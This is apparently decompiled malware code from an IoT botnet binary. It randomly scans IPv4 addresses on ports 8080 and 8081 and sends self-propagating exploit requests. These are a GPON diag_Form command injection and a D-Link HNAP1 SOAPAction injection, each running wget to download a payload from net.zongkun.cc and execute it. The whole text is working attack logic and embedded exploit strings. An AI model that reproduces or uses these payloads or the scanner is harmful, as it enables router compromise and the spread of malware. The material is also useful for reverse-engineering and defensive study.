          puVar15 = puVar3 + local_734 * 0x196;
          uVar18 = puVar15[2];
          if (uVar18 != 0) {
            if (DAT_000975e4 - puVar15[1] < 6) {
              uVar1 = uVar18;
              if (uVar18 != 1) {
                uVar1 = uVar18 - 3;
              }
              if (uVar1 != 0 && (uVar18 != 1 && uVar18 - 3 != 1)) {
                iVar4 = FUN_000387b0();
                uVar18 = *puVar15;
                if ((int)uVar13 < (int)uVar18) {
                  uVar13 = uVar18;
                }
                auStack_718[iVar4] = auStack_718[iVar4] | 1 << (uVar18 & 0x1f);
              }
              else {
                iVar4 = FUN_000387b0();
                uVar18 = *puVar15;
                if ((int)uVar5 < (int)uVar18) {
                  uVar5 = uVar18;
                }
                local_698[iVar4] = local_698[iVar4] | 1 << (uVar18 & 0x1f);
              }
            }
            else {
              FUN_00035324(puVar3[local_734 * 0x196]);
              *puVar15 = 0xffffffff;
              puVar15[2] = 0;
              FUN_0002f648(puVar15[0x114]);
              puVar15[0x195] = 0;
              FUN_0001fcb0(puVar15 + 6,0x438);
            }
          }
          local_734 = local_734 + 1;
          puVar3 = DAT_0009a6e0;
        } while (local_734 < 0x100);
        if ((int)uVar5 <= (int)uVar13) {
          uVar5 = uVar13;
        }
        local_720 = 0;
        uStack_71c = 0;
        local_728 = 3;
        uStack_724 = 0;
        FUN_00037220(uVar5 + 1,auStack_718,unaff_r9,0,&local_728);
        DAT_000975e4 = FUN_000330ec(0);
        local_734 = 0;
        piVar17 = (int *)0x658;
      }
      puVar3 = DAT_0009a6e0;
      iVar4 = (int)piVar17 * local_734;
      local_744 = DAT_0009a6e0;
      puVar15 = (uint *)((int)DAT_0009a6e0 + iVar4);
    } while (*(int *)((int)DAT_0009a6e0 + iVar4) == -1);
    iVar6 = FUN_000387b0();
    uVar5 = *(uint *)((int)puVar3 + iVar4);
    if ((local_698[iVar6] & 1 << (uVar5 & 0x1f)) != 0) {
      puVar7 = &local_72c;
      local_72c = 4;
      local_730 = 0;
      iVar6 = FUN_00038090();
      if (iVar6 != 0 || local_730 != 0) {
        FUN_00035324(*(undefined4 *)((int)puVar3 + iVar4));
        *(undefined4 *)((int)puVar3 + iVar4) = 0xffffffff;
        puVar15[2] = 0;
        goto LAB_000173fc;
      }
      if (puVar15[2] == 3) {
        puVar10 = puVar15 + 0x115;
        FUN_0001fc40(puVar10,
                     "POST /GponForm/diag_Form?images/ HTTP/1.1\r\nUser-Agent: Hello, World\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nXWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=`busybox+wget+http://net.zongkun.cc/xGclgUxbvseDDgFZ1hngQVpBNy7cg1NG85e3TM6XVq5GRSth4VcyBYvy0l9uTpfY+-O+/tmp/gaf;sh+/tmp/gaf`&ipv=0"
                    );
        uVar14 = *(undefined4 *)((int)puVar3 + iVar4);
        uVar9 = FUN_0001fbbc(puVar10);
        FUN_00038424(uVar14,puVar10,uVar9,0x4000,puVar7);
        FUN_0001fcb0(puVar10,0x100);
        FUN_0001fcb0(puVar15 + 6,0x438);
        puVar15[2] = 0;
        FUN_00035324(*(undefined4 *)((int)puVar3 + iVar4));
        *(undefined4 *)((int)puVar3 + iVar4) = 0xffffffff;
        goto LAB_000173fc;
      }
      if (puVar15[2] == 4) {
        puVar15[2] = 0;
        goto LAB_000173fc;
      }
      uVar5 = FUN_0002ee64(0x100);
      puVar15[0x114] = uVar5;
      puVar15[2] = 3;
      uVar5 = *(uint *)((int)puVar3 + iVar4);
    }
    iVar6 = FUN_000387b0(uVar5);
    uVar5 = *(uint *)((int)puVar3 + iVar4);
    if (((auStack_718[iVar6] & 1 << (uVar5 & 0x1f)) == 0) || (puVar15[2] == 0)) goto LAB_000173fc;
    local_754 = puVar15 + 6;
  } while( true );
  FUN_00035324(*puVar15);
  FUN_00016dfc(puVar15);
  goto LAB_000176fc;
}

// ---- FUN_000178f4 @ 000178f4 ----

void FUN_000178f4(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_000179f8;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x100);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_00097618;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 2U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 2U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_000179f8) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_000179fc @ 000179fc ----

void FUN_000179fc(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_00017a34 @ 00017a34 ----
void FUN_00017a34(undefined4 param_1,undefined4 param_2)

{
  undefined2 uVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  int *piVar5;
  undefined4 *puVar6;
  undefined4 *puVar7;
  int iVar8;
  uint uVar9;
  undefined4 uVar10;
  undefined4 uVar11;
  undefined4 *puVar12;
  int unaff_r5;
  uint uVar13;
  uint *puVar14;
  undefined1 *unaff_r10;
  undefined4 *puVar15;
  int *local_750;
  uint local_740;
  int local_73c;
  int local_734;
  int local_730;
  undefined4 local_72c;
  undefined4 local_728;
  undefined4 uStack_724;
  undefined4 local_720;
  undefined4 uStack_71c;
  uint auStack_718 [32];
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  
  local_2c = *DAT_00018370;
  local_734 = 0;
  DAT_00097648 = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_00097648 || DAT_00097648 == -1) {
    if (local_2c != *DAT_00018370) {
      FUN_00038940();
    }
    return;
  }
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_00097618 = FUN_000330ec(0);
  DAT_0009a6e0 = (undefined4 *)FUN_000300c0(0x80,0x518);
  puVar6 = DAT_0009a6e0 + 0xa300;
  puVar7 = DAT_0009a6e0;
  do {
    puVar7[2] = 0;
    puVar15 = puVar7 + 0x146;
    *puVar7 = 0xffffffff;
    puVar7 = puVar15;
  } while (puVar6 != puVar15);
  local_734 = 0x80;
  uVar2 = FUN_00038790(2,3,6);
  DAT_00097644 = uVar2;
  if (uVar2 != 0xffffffff) {
    uVar3 = FUN_000353dc(uVar2,3,0);
    FUN_000353dc(uVar2,4,uVar3 | 0x800);
    local_734 = 1;
    iVar4 = FUN_000385e0(DAT_00097644,0,3,&local_734,4);
    if (iVar4 == 0) {
      do {
        uVar3 = FUN_0001c3dc();
        local_740 = uVar3 & 0xffff;
      } while (((uVar3 & 0xff) << 8 | uVar3 >> 8 & 0xff) < 0x400);
      unaff_r10 = &DAT_0009761c;
      uVar2 = 0x18409;
      DAT_0009761c = 0x45;
      DAT_0009761e = 0x2800;
      DAT_00097620 = FUN_0001c3dc();
      DAT_00097630 = (undefined2)uVar3;
      DAT_0009763c = DAT_0009763c & 0xf | 0x50;
      DAT_00097624 = 0x640;
      DAT_00097632 = 0x911f;
      DAT_0009763e = FUN_0001c3dc();
      DAT_0009763d = DAT_0009763d | 2;
      local_750 = &DAT_00097618;
      goto LAB_00017c18;
    }
    FUN_00035324(DAT_00097644);
  }
  FUN_00022258(0);
  do {
    local_734 = 0;
    do {
      local_698 = 0;
      local_694 = 0;
      local_690 = 0;
      local_68c = 0;
      uVar1 = FUN_0001c3dc();
      iVar4 = DAT_0009a6e8;
      *(undefined2 *)(unaff_r10 + 4) = uVar1;
      *(int *)(unaff_r10 + 0xc) = iVar4;
      do {
        do {
          while( true ) {
            uVar3 = FUN_0001c3dc();
            uVar13 = uVar3 & 0xff;
            if (0x10 < uVar13) break;
            if ((uVar2 >> uVar13 & 1) == 0) {
              uVar9 = (uVar3 << 0x10) >> 0x18;
LAB_00017fd8:
              if (uVar9 < 0x40 || uVar13 != 100) {
                if (uVar13 != 0xa9 || uVar9 != 0xff) {
                  if (uVar9 < 0x12 || uVar13 != 0xc6) {
                    if (uVar13 < 0xe0) {
                      if (uVar13 < 0x38) {
                        if (uVar13 < 0x1a) {
                          if (0x10 < uVar13 - 6) goto LAB_00017ffc;
                          uVar13 = 0x6008c0 >> uVar13;
                        }
                        else {
                          uVar13 = 0x2000009d >> (uVar13 - 0x1a & 0xff);
                        }
                        if ((uVar13 & 1) == 0) goto LAB_00017ffc;
                      }
                      else if (1 < (uVar13 + 0x2a & 0xff)) goto LAB_00017ffc;
                    }
                  }
                  else if (0x13 < uVar9) goto LAB_00017ffc;
                }
              }
              else if (0x7e < uVar9) goto LAB_00017ffc;
            }
          }
        } while (((uVar13 == 0x38) || (uVar13 == 0x7f)) ||
                (uVar9 = (uVar3 << 0x10) >> 0x18, uVar13 == 0xc0 && uVar9 == 0xa8));
        if (uVar9 < 0x10 || uVar13 != 0xac) goto LAB_00017fd8;
      } while (uVar9 < 0x20);
LAB_00017ffc:
      *(uint *)(unaff_r10 + 0x10) = uVar3;
      *(undefined2 *)(unaff_r10 + 10) = 0;
      uVar1 = FUN_00012e74(&DAT_0009761c,0x14);
      iVar4 = DAT_00018374;
      *(undefined2 *)(unaff_r10 + 10) = uVar1;
      *(undefined4 *)(unaff_r10 + 0x18) = *(undefined4 *)(unaff_r10 + 0x10);
      *(undefined2 *)(unaff_r10 + 0x16) = 0x911f;
      *(undefined2 *)(unaff_r10 + 0x24) = 0;
      uVar1 = FUN_00012ed4(iVar4 + -0x14,iVar4,0x1400,0x14);
      *(undefined2 *)(unaff_r10 + 0x24) = uVar1;
      local_694 = *(undefined4 *)(unaff_r10 + 0x10);
      local_698 = CONCAT22(*(undefined2 *)(unaff_r10 + 0x16),2);
      FUN_000384fc(DAT_00097644,&DAT_0009761c,0x28,0x4000,&local_698,0x10);
      local_734 = local_734 + 1;
      local_73c = unaff_r5;
    } while (local_734 < 0xa0);
    do {
      iVar4 = 0;
      piVar5 = (int *)FUN_0002165c();
      while( true ) {
        do {
          *piVar5 = 0;
          uVar3 = FUN_00038344(DAT_00097644,auStack_618,0x5ea,0x4000,0,0);
          puVar7 = DAT_0009a6e0;
          if (((int)uVar3 < 1) || (*piVar5 == 0xb)) goto LAB_00017d4c;
        } while ((((uVar3 < 0x28) || ((local_608 != DAT_0009a6e8 || (local_60f != '\x06')))) ||
                 (local_604 != -0x6ee1)) ||
                ((((local_602 != local_740 || ((local_5f7 & 0x12) != 0x12)) ||
                  ((local_5f7 & 5) != 0)) ||
                 (uVar3 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                           (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                 local_60c !=
                 (uVar3 * 0x1000000 | (uVar3 >> 8 & 0xff) << 0x10 | (uVar3 >> 0x10 & 0xff) << 8 |
                 uVar3 >> 0x18)))));
        if (0x7f < iVar4) break;
        puVar6 = DAT_0009a6e0 + iVar4 * 0x146;
        while (puVar6[2] != 0) {
          iVar4 = iVar4 + 1;
          puVar6 = puVar6 + 0x146;
          if (iVar4 == 0x80) goto LAB_00017d4c;
        }
        puVar6[3] = local_60c;
        *(undefined2 *)(puVar6 + 4) = 0x911f;
        FUN_000178f4();
      }
LAB_00017d4c:
      FUN_00031a70(auStack_718,0,0x80);
      FUN_00031a70(&local_698,0,0x80);
      uVar13 = 0;
      uVar3 = 0;
      local_734 = 0;
      do {
        puVar14 = puVar7 + local_734 * 0x146;
        if (puVar14[2] != 0) {
          if (*local_750 - puVar14[1] < 6) {
            if (puVar14[2] - 1 < 3) {
              iVar4 = FUN_000387b0();
              uVar9 = *puVar14;
              if ((int)uVar13 < (int)uVar9) {
                uVar13 = uVar9;
              }
              (&local_698)[iVar4] = (&local_698)[iVar4] | 1 << (uVar9 & 0x1f);
            }
            else {
              iVar4 = FUN_000387b0();
              uVar9 = *puVar14;
              if ((int)uVar3 < (int)uVar9) {
                uVar3 = uVar9;
              }
              auStack_718[iVar4] = auStack_718[iVar4] | 1 << (uVar9 & 0x1f);
            }
          }
          else {
            FUN_00035324(puVar7[local_734 * 0x146]);
            *puVar14 = 0xffffffff;
            puVar14[2] = 0;
            FUN_0001fcb0(puVar14 + 6,0x100);
          }
        }
        local_734 = local_734 + 1;
        puVar7 = DAT_0009a6e0;
      } while (local_734 < 0x80);
      if ((int)uVar3 < (int)uVar13) {
        uVar3 = uVar13;
      }
      local_720 = 0;
      uStack_71c = 0;
      local_728 = 1;
      uStack_724 = 0;
      FUN_00037220(uVar3 + 1,auStack_718,&local_698,0,&local_728);
      iVar4 = FUN_000330ec(0);
      local_734 = 0;
      *local_750 = iVar4;
      do {
        iVar4 = local_734;
        puVar7 = DAT_0009a6e0;
        puVar6 = DAT_0009a6e0 + local_734 * 0x146;
        if (DAT_0009a6e0[local_734 * 0x146] != -1) {
          iVar8 = FUN_000387b0();
          if (((&local_698)[iVar8] & 1 << (puVar7[iVar4 * 0x146] & 0x1f)) == 0) {
LAB_00017f0c:
            iVar8 = FUN_000387b0();
            if (((auStack_718[iVar8] & 1 << (puVar7[iVar4 * 0x146] & 0x1f)) != 0) &&
               (puVar6[2] != 0)) {
              puVar15 = puVar6 + 6;
              do {
                if (puVar6[5] == 0x100) {
                  FUN_000317c0(puVar15,puVar6 + 0x16,0xc0);
                  puVar6[5] = 0xc0;
                }
                *piVar5 = 0;
                iVar8 = FUN_000179fc(*puVar6,(int)puVar15 + puVar6[5],0x100 - puVar6[5],0x4000);
                if (iVar8 == 0) {
                  *piVar5 = 0x68;
LAB_00018220:
                  if (puVar6[2] != 2) {
                    FUN_00035324(*puVar6);
                    puVar7[iVar4 * 0x146] = 0xffffffff;
                    puVar6[2] = 0;
                    FUN_0001fcb0(puVar15,0x100);
                    break;
                  }
                  FUN_00035324(*puVar6);
                  FUN_000178f4(puVar6);
                }
                else {
                  if (iVar8 == -1) {
                    if (*piVar5 != 0xb) goto LAB_00018220;
                    break;
                  }
                  puVar6[5] = puVar6[5] + iVar8;
                  puVar6[1] = *local_750;
                  iVar8 = FUN_0001fbbc(puVar15);
                  *(undefined1 *)((int)puVar6 + iVar8 + 0x18) = 0;
                }
              } while (puVar6[2] != 0);
            }
          }
          else {
            puVar15 = &local_72c;
            local_72c = 4;
            local_730 = 0;
            iVar8 = FUN_00038090();
            if (iVar8 == 0 && local_730 == 0) {
              if (puVar6[2] != 2) {
                if (puVar6[2] != 3) {
                  puVar6[2] = 2;
                  goto LAB_00017f0c;
                }
                FUN_00035324(puVar7[iVar4 * 0x146]);
                goto LAB_000181a4;
              }
              puVar12 = puVar6 + 0x46;
              FUN_0001fc40(puVar12,
                           "POST /HNAP1/ HTTP/1.0\r\nContent-Type: text/xml; charset=\"utf-8\"\r\nSOAPAction: http://purenetworks.com/HNAP1/`cd /tmp && rm -rf * && wget http://net.zongkun.cc/HtgywqfUW1oeznWgpKPksPQTK69WyT6AqtmipfUMo9mJageutPOG1AelELkh698s -O YkNet.mips && chmod +x YkNet.mips;./YkNet.mips hnap.selfrep`\r\nContent-Length: 535\r\n\r\n<?xml version=\"1.0\" encoding=\"utf-8\"?><soap:Envelope xmlns:xsi=\"http://www.w3.org/2001/XMLSchema-instance\" xmlns:xsd=\"http://www.w3.org/2001/XMLSchema\" xmlns:soap=\"http://schemas.xmlsoap.org/soap/envelope/\"><soap:Body><AddPortMapping xmlns=\"http://purenetworks.com/HNAP1/\"><PortMappingDescription>foobar</PortMappingDescription><InternalClient>192.168.0.100</InternalClient><PortMappingProtocol>TCP</PortMappingProtocol><ExternalPort>1234</ExternalPort><InternalPort>1234</InternalPort></AddPortMapping></soap:Body></soap:Envelope>\r\n\r\n"
                          );
              uVar10 = puVar7[iVar4 * 0x146];
              uVar11 = FUN_0001fbbc(puVar12);
              FUN_00038424(uVar10,puVar12,uVar11,0x4000,puVar15);
              FUN_0001fcb0(puVar12,0x400);
              FUN_0001fcb0(puVar6 + 6,0x100);
              FUN_00035324(puVar7[iVar4 * 0x146]);
              FUN_000178f4(puVar6);
              uVar11 = 3;
            }
            else {
              FUN_00035324(puVar7[iVar4 * 0x146]);
LAB_000181a4:
              puVar7[iVar4 * 0x146] = 0xffffffff;
              uVar11 = 0;
            }
            puVar6[2] = uVar11;
          }
        }
        local_734 = local_734 + 1;
      } while (local_734 < 0x80);
LAB_00017c18:
      unaff_r5 = *local_750;
    } while (unaff_r5 == local_73c);
  } while( true );
}

// ---- FUN_00018378 @ 00018378 ----

void FUN_00018378(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_0001847c;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x100);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_0009764c;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 2U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 2U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_0001847c) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_00018480 @ 00018480 ----

void FUN_00018480(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_000184b8 @ 000184b8 ----
void FUN_000184b8(undefined4 param_1,undefined4 param_2)

{
  undefined2 uVar1;
  undefined4 *puVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  int *piVar6;
  undefined4 *puVar7;
  undefined4 *puVar8;
  int iVar9;
  uint uVar10;
  undefined4 uVar11;
  undefined4 uVar12;
  uint uVar13;
  undefined4 *puVar14;
  uint *puVar15;
  undefined1 *unaff_r10;
  int *local_75c;
  uint local_74c;
  undefined4 *local_748;
  uint local_744;
  int local_740;
  uint local_73c;
  int local_734;
  int local_730;
  undefined4 local_72c;
  undefined4 local_728;
  undefined4 uStack_724;
  undefined4 local_720;
  undefined4 uStack_71c;
  uint auStack_718 [32];
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  
  local_2c = *DAT_00018e70;
  local_734 = 0;
  DAT_0009767c = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_0009767c || DAT_0009767c == -1) {
    if (local_2c != *DAT_00018e70) {
      FUN_00038940();
    }
    return;
  }
  puVar14 = &DAT_0009764c;
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_0009764c = FUN_000330ec(0);
  DAT_0009a6e0 = (undefined4 *)FUN_000300c0(0x100,0x518);
  puVar7 = DAT_0009a6e0 + 0x14600;
  puVar8 = DAT_0009a6e0;
  do {
    puVar8[2] = 0;
    puVar2 = puVar8 + 0x146;
    *puVar8 = 0xffffffff;
    puVar8 = puVar2;
  } while (puVar2 != puVar7);
  local_734 = 0x100;
  uVar3 = FUN_00038790(2,3,6);
  DAT_00097678 = uVar3;
  if (uVar3 != 0xffffffff) {
    uVar4 = FUN_000353dc(uVar3,3,0);
    FUN_000353dc(uVar3,4,uVar4 | 0x800);
    local_734 = 1;
    iVar5 = FUN_000385e0(DAT_00097678,0,3,&local_734,4);
    if (iVar5 == 0) {
      do {
        uVar3 = FUN_0001c3dc();
        local_74c = uVar3 & 0xffff;
      } while (((uVar3 & 0xff) << 8 | uVar3 >> 8 & 0xff) < 0x400);
      unaff_r10 = &DAT_00097650;
      DAT_00097650 = 0x45;
      DAT_00097652 = 0x2800;
      DAT_00097654 = FUN_0001c3dc();
      DAT_00097664 = (undefined2)uVar3;
      uVar3 = 0x18409;
      DAT_00097670 = DAT_00097670 & 0xf | 0x50;
      DAT_00097658 = 0x640;
      DAT_00097666 = 0x5f91;
      DAT_00097672 = FUN_0001c3dc();
      DAT_00097671 = DAT_00097671 | 2;
      local_75c = &DAT_0009764c;
      local_744 = 0x2000009d;
      local_740 = 0x55555556;
      goto LAB_000186ac;
    }
    FUN_00035324(DAT_00097678);
  }
  FUN_00022258(0);
  do {
    local_734 = 0;
    do {
      local_698 = 0;
      local_694 = 0;
      local_690 = 0;
      local_68c = 0;
      uVar1 = FUN_0001c3dc();
      iVar5 = DAT_0009a6e8;
      *(undefined2 *)(unaff_r10 + 4) = uVar1;
      *(int *)(unaff_r10 + 0xc) = iVar5;
      do {
        do {
          while( true ) {
            uVar4 = FUN_0001c3dc();
            uVar13 = uVar4 & 0xff;
            if (0x10 < uVar13) break;
            if ((uVar3 >> uVar13 & 1) == 0) {
              uVar10 = (uVar4 << 0x10) >> 0x18;
LAB_00018a4c:
              if (uVar10 < 0x40 || uVar13 != 100) {
                if (uVar13 != 0xa9 || uVar10 != 0xff) {
                  if (uVar10 < 0x12 || uVar13 != 0xc6) {
                    if (uVar13 < 0xe0) {
                      if (uVar13 < 0x38) {
                        if (uVar13 < 0x1a) {
                          if (0x10 < uVar13 - 6) goto LAB_00018a70;
                          uVar13 = 0x6008c0 >> uVar13;
                        }
                        else {
                          uVar13 = local_744 >> (uVar13 - 0x1a & 0xff);
                        }
                        if ((uVar13 & 1) == 0) goto LAB_00018a70;
                      }
                      else if (1 < (uVar13 + 0x2a & 0xff)) goto LAB_00018a70;
                    }
                  }
                  else if (0x13 < uVar10) goto LAB_00018a70;
                }
              }
              else if (0x7e < uVar10) goto LAB_00018a70;
            }
          }
        } while (((uVar13 == 0x38) || (uVar13 == 0x7f)) ||
                (uVar10 = (uVar4 << 0x10) >> 0x18, uVar13 == 0xc0 && uVar10 == 0xa8));
        if (uVar10 < 0x10 || uVar13 != 0xac) goto LAB_00018a4c;
      } while (uVar10 < 0x20);
LAB_00018a70:
      uVar13 = uVar4 >> 0x18;
      iVar5 = thunk_FUN_0002257c();
      iVar9 = iVar5 + ((int)((ulonglong)((longlong)local_740 * (longlong)iVar5) >> 0x20) -
                      (iVar5 >> 0x1f)) * -3;
      if (iVar9 == 0) {
        local_73c = uVar13 << 0x18 | (uVar4 >> 0x10 & 0xff) << 0x10 | (uVar4 >> 8 & 0xff) << 8 |
                    0x9c;
      }
      else if (iVar9 == 1) {
        local_73c = uVar13 << 0x18 | (uVar4 >> 0x10 & 0xff) << 0x10 | (uVar4 >> 8 & 0xff) << 8 |
                    0xc5;
      }
      else if (iVar9 == 2) {
        local_73c = uVar13 << 0x18 | (uVar4 >> 0x10 & 0xff) << 0x10 | (uVar4 >> 8 & 0xff) << 8 |
                    0x29;
      }
      *(uint *)(unaff_r10 + 0x10) = local_73c;
      *(undefined2 *)(unaff_r10 + 10) = 0;
      uVar1 = FUN_00012e74(unaff_r10,0x14,(int)((longlong)local_740 * (longlong)iVar5));
      iVar5 = DAT_00018e74;
      *(undefined2 *)(unaff_r10 + 10) = uVar1;
      *(undefined4 *)(unaff_r10 + 0x18) = *(undefined4 *)(unaff_r10 + 0x10);
      *(undefined2 *)(unaff_r10 + 0x16) = 0x5f91;
      *(undefined2 *)(unaff_r10 + 0x24) = 0;
      uVar1 = FUN_00012ed4(iVar5 + -0x14,iVar5,0x1400,0x14);
      *(undefined2 *)(unaff_r10 + 0x24) = uVar1;
      local_694 = *(undefined4 *)(unaff_r10 + 0x10);
      local_698 = CONCAT22(*(undefined2 *)(unaff_r10 + 0x16),2);
      FUN_000384fc(DAT_00097678,unaff_r10,0x28,0x4000,&local_698,0x10);
      local_734 = local_734 + 1;
      local_748 = puVar14;
    } while (local_734 < 0x140);
    do {
      iVar5 = 0;
      piVar6 = (int *)FUN_0002165c();
      while( true ) {
        do {
          *piVar6 = 0;
          uVar4 = FUN_00038344(DAT_00097678,auStack_618,0x5ea,0x4000,0,0);
          puVar8 = DAT_0009a6e0;
          if (((int)uVar4 < 1) || (*piVar6 == 0xb)) goto LAB_000187dc;
        } while ((((uVar4 < 0x28) || ((local_608 != DAT_0009a6e8 || (local_60f != '\x06')))) ||
                 (local_604 != 0x5f91)) ||
                ((((local_602 != local_74c || ((local_5f7 & 0x12) != 0x12)) ||
                  ((local_5f7 & 5) != 0)) ||
                 (uVar4 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                           (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                 local_60c !=
                 (uVar4 * 0x1000000 | (uVar4 >> 8 & 0xff) << 0x10 | (uVar4 >> 0x10 & 0xff) << 8 |
                 uVar4 >> 0x18)))));
        if (0xff < iVar5) break;
        puVar7 = DAT_0009a6e0 + iVar5 * 0x146;
        while (puVar7[2] != 0) {
          iVar5 = iVar5 + 1;
          puVar7 = puVar7 + 0x146;
          if (iVar5 == 0x100) goto LAB_000187dc;
        }
        puVar7[3] = local_60c;
        *(undefined2 *)(puVar7 + 4) = 0x5f91;
        FUN_00018378();
      }
LAB_000187dc:
      FUN_00031a70(auStack_718,0,0x80);
      FUN_00031a70(&local_698,0,0x80);
      uVar13 = 0;
      uVar4 = 0;
      local_734 = 0;
      do {
        puVar15 = puVar8 + local_734 * 0x146;
        if (puVar15[2] != 0) {
          if (*local_75c - puVar15[1] < 6) {
            if (puVar15[2] - 1 < 3) {
              iVar5 = FUN_000387b0();
              uVar10 = *puVar15;
              if ((int)uVar13 < (int)uVar10) {
                uVar13 = uVar10;
              }
              (&local_698)[iVar5] = (&local_698)[iVar5] | 1 << (uVar10 & 0x1f);
            }
            else {
              iVar5 = FUN_000387b0();
              uVar10 = *puVar15;
              if ((int)uVar4 < (int)uVar10) {
                uVar4 = uVar10;
              }
              auStack_718[iVar5] = auStack_718[iVar5] | 1 << (uVar10 & 0x1f);
            }
          }
          else {
            FUN_00035324(puVar8[local_734 * 0x146]);
            *puVar15 = 0xffffffff;
            puVar15[2] = 0;
            FUN_0001fcb0(puVar15 + 6,0x100);
          }
        }
        local_734 = local_734 + 1;
        puVar8 = DAT_0009a6e0;
      } while (local_734 < 0x100);
      if ((int)uVar4 < (int)uVar13) {
        uVar4 = uVar13;
      }
      local_720 = 0;
      uStack_71c = 0;
      local_728 = 1;
      uStack_724 = 0;
      FUN_00037220(uVar4 + 1,auStack_718,&local_698,0,&local_728);
      iVar5 = FUN_000330ec(0);
      local_734 = 0;
      *local_75c = iVar5;
      do {
        iVar5 = local_734;
        puVar8 = DAT_0009a6e0;
        puVar7 = DAT_0009a6e0 + local_734 * 0x146;
        if (DAT_0009a6e0[local_734 * 0x146] != -1) {
          iVar9 = FUN_000387b0();
          if (((&local_698)[iVar9] & 1 << (puVar8[iVar5 * 0x146] & 0x1f)) == 0) {
LAB_00018990:
            iVar9 = FUN_000387b0();
            if (((auStack_718[iVar9] & 1 << (puVar8[iVar5 * 0x146] & 0x1f)) != 0) &&
               (puVar7[2] != 0)) {
              puVar14 = puVar7 + 6;
              do {
                if (puVar7[5] == 0x100) {
                  FUN_000317c0(puVar14,puVar7 + 0x16,0xc0);
                  puVar7[5] = 0xc0;
                }
                *piVar6 = 0;
                iVar9 = FUN_00018480(*puVar7,(int)puVar14 + puVar7[5],0x100 - puVar7[5],0x4000);
                if (iVar9 == 0) {
                  *piVar6 = 0x68;
LAB_00018cc0:
                  if (puVar7[2] != 2) {
                    FUN_00035324(*puVar7);
                    puVar8[iVar5 * 0x146] = 0xffffffff;
                    puVar7[2] = 0;
                    FUN_0001fcb0(puVar14,0x100);
                    break;
                  }
                  FUN_00035324(*puVar7);
                  FUN_00018378(puVar7);
                }
                else {
                  if (iVar9 == -1) {
                    if (*piVar6 != 0xb) goto LAB_00018cc0;
                    break;
                  }
                  puVar7[5] = puVar7[5] + iVar9;
                  puVar7[1] = *local_75c;
                  iVar9 = FUN_0001fbbc(puVar14);
                  *(undefined1 *)((int)puVar7 + iVar9 + 0x18) = 0;
                }
              } while (puVar7[2] != 0);
            }
          }
          else {
            puVar14 = &local_72c;
            local_72c = 4;
